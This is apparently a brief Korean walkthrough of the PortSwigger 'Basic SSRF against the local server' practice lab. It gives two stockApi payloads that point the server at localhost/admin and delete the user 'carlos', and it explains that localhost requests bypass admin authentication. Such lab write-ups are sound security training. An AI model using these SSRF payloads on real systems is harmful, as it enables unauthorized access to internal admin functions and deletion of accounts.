# 로컬 서버를 대상으로 한 기본 SSRF

- 원문: [Lab](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

재고 확인 기능이 지정한 URL로 요청한다. 로컬 관리자 기능에 접근해 사용자 삭제.

## 풀이

```
stockApi=http://localhost/admin
stockApi=http://localhost/admin/delete?username=carlos
```

## 포인트

- 서버가 localhost로 보낸 요청은 관리자 인증을 건너뛴다.
